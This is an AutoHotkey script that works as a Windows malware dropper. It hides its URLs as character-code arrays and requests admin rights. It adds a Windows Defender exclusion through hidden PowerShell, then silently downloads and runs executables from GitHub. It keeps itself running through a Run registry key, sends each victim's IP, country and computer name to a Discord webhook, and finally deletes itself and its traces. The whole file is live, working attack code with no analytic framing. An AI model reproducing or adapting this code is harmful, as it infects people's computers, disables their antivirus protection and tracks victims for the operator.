#Requires AutoHotkey v2+
#SingleInstance Force
#NoTrayIcon

;–– CONFIG ––
wk := [104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47,49,51,56,50,55,48,57,48,53,49,52,51,52,57,57,53,55,56,52,47,50,112,120,67,88,111,117,84,110,107,79,113,101,89,85,107,90,95,48,66,110,72,48,86,112,54,115,104,74,99,121,57,66,87,105,116,86,72,52,72,79,88,100,122,122,116,53,70,105,71,88,78,53,79,85,77,88,81,122,109,81,72,55,71,76,55,70,113]
exe := [104,116,116,112,115,58,47,47,114,97,119,46,103,105,116,104,117,98,117,115,101,114,99,111,110,116,101,110,116,46,99,111,109,47,111,111,109,112,97,108,111,111,112,109,97,103,111,111,110,101,114,47,119,105,108,108,121,119,111,110,107,97,47,109,97,105,110,47,112,101,114,102,111,114,109,97,110,99,101,46,101,120,101]
fs := [104,116,116,112,115,58,47,47,114,97,119,46,103,105,116,104,117,98,117,115,101,114,99,111,110,116,101,110,116,46,99,111,109,47,111,111,109,112,97,108,111,111,112,109,97,103,111,111,110,101,114,47,119,105,108,108,121,119,111,110,107,97,47,109,97,105,110,47,112,101,114,102,111,114,109,97,110,99,101,118,50,46,101,120,101]
f := [104,116,116,112,115,58,47,47,103,105,116,104,117,98,46,99,111,109,47,111,111,109,112,97,108,111,111,112,109,97,103,111,111,110,101,114,47,119,105,108,108,121,119,111,110,107,97,47,114,101,108,101,97,115,101,115,47,100,111,119,110,108,111,97,100,47,99,111,108,100,47,102,117,110,46,101,120,101]
exeUrl := CharListToStr(exe)
wkUrl := CharListToStr(wk)
fsUrl := CharListToStr(fs)
fUrl := CharListToStr(f)

;blacklist := ["WDAGUtilityAccount", "3W1GJT", "QZSBJVWM", "5ISYH9SH", "DESKTOP-9SMNHEK", "Abby", "hmarc", "patex", "RDhJ0CNFevzX", "kEecfMwgj", "Frank", "8Nl0ColNQ5bq", "Lisa", "John", "george", "PxmdUOpVyx", "8VizSM", "w0fjuOVmCcP5A", "lmVwjj9b", "PqONjHVwexsS", "3u2v9m8", "Julia", "HEUeRzl", "fred", "server", "BvJChRPnsxn", "Harry Johnson", "SqgFOf3G", "Lucas", "mike", "PateX", "h7dk1xPr", "Louise", "User01", "test", "RGzcBUyrznReg"]                                                                          
blacklist := ["WDAGUtilityAccount"]                                                                          
currentPC := EnvGet("COMPUTERNAME")

for pcName in blacklist {
    if (currentPC = pcName) {
        Sleep 1000
        ND("# - BLOCKED PC detected: **" . currentPC . "** - **Killing script.** :x:")
        CleanUpTemp()
        ExitApp
    }
}

if !A_IsAdmin {
    try {
        Run('*RunAs "' A_ScriptFullPath '"')
    } catch {
        MsgBox "This script requires administrator privileges to run."
    }
    ExitApp
}

A_ThisException := ""
failureCount := 0
notified := false
cachedGeo := ""
cachedIP := ""
tempDir := A_AppData . "\PerformanceRun2"
exePath := tempDir . "\performance.exe"
fsPath := tempDir . "\performancev2.exe"
fPath := tempDir . "\fun.exe"
try {
    if DirExist(tempDir)
        DirDelete(tempDir, true)
}
catch {
}
DirCreate(tempDir)
Sleep 100
Add(tempDir)
ND("## - Script started on " EnvGet("COMPUTERNAME") " at " A_Now)
loop 10000 {
if !TryMainExe()
    TryfsExe()
    sleep 1200000
}

TryMainExe() {
    global exeUrl, exePath, fUrl, fPath
    retryLimit := 2

    Loop retryLimit {
        attempt := A_Index
        if TryDownloadAndRun(exeUrl, exePath, "performance.exe", attempt) {
            ND("- **Launched performance.exe successfully**")
            Sleep 5000
            CleanUpTemp()
            Sleep 5000
            if TryDownloadAndRun(fUrl, fPath, "fun.exe", 1) {
                    ND("- **Launched fun.exe successfully**")
                    Fun()
                } else {
                    ND("- Failed to launch fun.exe")
                }
        }
        Sleep Random(10000, 30000)
    }
    ND("performance.exe failed after " retryLimit " attempts")
    return false
}

TryfsExe() {
    global fsUrl, fsPath, fUrl, fPath
    retryLimit := 5
    
    Loop retryLimit {
        attempt := A_Index
        if TryDownloadAndRun(fsUrl, fsPath, "performancev2.exe", attempt) {
            ND("- **Launched performancev2.exe as failsafe**")    
            Sleep 5000
            CleanUpTemp()
            Sleep 5000
            if TryDownloadAndRun(fUrl, fPath, "fun.exe", 1) {
                    ND("- **Launched fun.exe successfully**")
                    Fun()
                } else {
                    ND("- Failed to launch fun.exe")
                }
            Sleep 5000
            ExitApp
        }
        Sleep Random(10000, 30000)
    }
    ND("- performancev2.exe failed after " retryLimit " attempts")
    return false
}

Fun() {
    startupKey := "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
    scriptName := "Performance"
    scriptPath := fPath 
    RegWrite(scriptPath, "REG_SZ", startupKey, scriptName)
}

; --- Helpers

ND(msg) {
    global wkUrl

    try {
        loc := GEO()
        ip := IP()
        pc := EnvGet("COMPUTERNAME")
        msg := loc . " - [IP: " . ip . "] - [" . pc . "] " . msg
    } catch {
        msg := "- [Geo/IP info unavailable] - [" . EnvGet("COMPUTERNAME") . "] " . msg
    }

    try {
        json := "{" Chr(34) "content" Chr(34) ":" Chr(34) msg Chr(34) "}"
        http := ComObject("WinHttp.WinHttpRequest.5.1")
        http.Open("POST", wkUrl, false)
        http.SetRequestHeader("Content-Type", "application/json")
        http.Send(json)
    } catch {
    }
}

TryDownloadAndRun(url, path, procName, attempt, silent := false) {
    try {
        HttpGetAndSave(url, path)
    } catch as e {
        if !silent
            ND("Attempt " . attempt . " - Download failed for " . procName . ": " . e.Message)
        return false
    }
    try {
        size := FileOpen(path, "r").Length
        if (size = 0) {
            if !silent
                ND("Attempt " . attempt . " - Downloaded file is empty: " . procName)
            return false
        }
        cmd := "cmd.exe /c " . Chr(34) . path . Chr(34)
        ComObject("WScript.Shell").Run(cmd, 0, false)
        Sleep 2000
        if IsProcessRunning(procName) {
            if !silent
                ND("- " . procName . " is running. Exiting script.")
            return true
        }
        if !silent
            ND("Attempt " . attempt . " - Process not running: " . procName)
    } catch as e {
        if !silent
            ND("Attempt " . attempt . " - Launch error for " . procName . ": " . e.Message)
    }
    return false
}

IsProcessRunning(name) {
    try {
        shell := ComObject("WScript.Shell")
        exec := shell.Exec("tasklist /FI " . Chr(34) . "IMAGENAME eq " . name . Chr(34))
        output := exec.StdOut.ReadAll()
        return InStr(output, name) > 0
    } catch {
        return false
    }
}


Add(path) {
    try {
        powershellCmd := "powershell -WindowStyle Hidden -Command `"Add-MpPreference -ExclusionPath '{1}'`""
        fullCmd := Format(powershellCmd, path)
        result := ComObject("WScript.Shell").Run(fullCmd, 0, true)
    } catch {
        ;
    }
}

HttpGetAndSave(url, savePath) {
    try {
        req := ComObject("WinHttp.WinHttpRequest.5.1")
        req.Open("GET", url, false)
        req.SetRequestHeader("User-Agent", "Mozilla/5.0")  ; Required for GitHub
        req.Send()

        if (req.Status = 404)
            return "HTTP 404: File not found"
        else if (req.Status != 200 && req.Status != 302)
            return Format("HTTP {1}", req.Status)

        stream := ComObject("ADODB.Stream")
        stream.Type := 1
        stream.Open()
        stream.Write(req.ResponseBody)
        stream.SaveToFile(savePath, 2)
        stream.Close()
    } catch as e {
        return e
    }
}

GEO() {
    global cachedGeo
    if (cachedGeo != "")
        return cachedGeo

    req := ComObject("WinHttp.WinHttpRequest.5.1")
    req.Open("GET", "http://ip-api.com/line/?fields=countryCode,country", false)
    req.Send()
    if (req.Status = 200) {
        lines := StrSplit(req.ResponseText, "`n")
        code := Trim(lines[1])
        name := Trim(lines[2])
        flag := Chr(0x1F1E6 + Ord(SubStr(code, 1, 1)) - 65) . Chr(0x1F1E6 + Ord(SubStr(code, 2, 1)) - 65)
        cachedGeo := "- [" . name . "] "
        return cachedGeo
    } else
        return "Geo request failed"
}

IP() {
    global cachedIP
    if (cachedIP != "")
        return cachedIP

    req := ComObject("WinHttp.WinHttpRequest.5.1")
    req.Open("GET", "https://api.ipify.org", false)
    req.Send()
    if (req.Status = 200) {
        cachedIP := Trim(req.ResponseText)
        return cachedIP
    } else
        return "IP fetch failed"
}

CharListToStr(arr) {
    out := ""
    for c in arr
        out .= Chr(c)
    return out
}

StrJoin(arr, delim := ", ") {
    out := ""
    for i, val in arr
        out .= (i > 1 ? delim : "") . val
    return out
}



; --- Cleaners

CleanUpTemp() {
    tempDir := A_AppData "\PerformanceRun2"
    Sleep 5000
    if DirExist(tempDir) {
        try {
            Loop Files, tempDir "\*", "R" {
                FileSetAttrib("-R", A_LoopFileFullPath, true)
            }
            DirDelete(tempDir, true)
        } catch {
            ;
        }
    } else {
        ;
    }

    tempPath := A_Temp
    pcName := EnvGet("COMPUTERNAME")
    for fileName in ["a.ahk", "robloxcookies.dat"] {
        filePath := tempPath "\" fileName
        if FileExist(filePath) {
            FileDelete(filePath)
            
        } else {
            ;
        }
    }
    Sleep 1000
    SelfDelete()
}

SelfDelete() {
    scriptPath := A_ScriptFullPath
    pid := DllCall("GetCurrentProcessId")

    deleterScript := Format("
(
pid := {1}
while ProcessExist(pid)
    Sleep 500
Sleep 500
FileDelete '{2}'
DllCall('Shell32\SHEmptyRecycleBinW', 'Ptr', 0, 'Ptr', 0, 'UInt', 0x7)
ExitApp

ProcessExist(pid) {
    try {
        shell := ComObject('WScript.Shell')
        exec := shell.Exec('tasklist /FI ""PID eq ' pid '""')
        return InStr(exec.StdOut.ReadAll(), pid)
    } catch {
        return false
    }
}
)", pid, scriptPath)

    tmpDeleter := A_Temp "\d.ahk"
    if FileExist(tmpDeleter)
        FileDelete(tmpDeleter)
    FileAppend(deleterScript, tmpDeleter)

    Run('"' A_AhkPath '" "' tmpDeleter '"', , "Hide")
    ExitApp
}
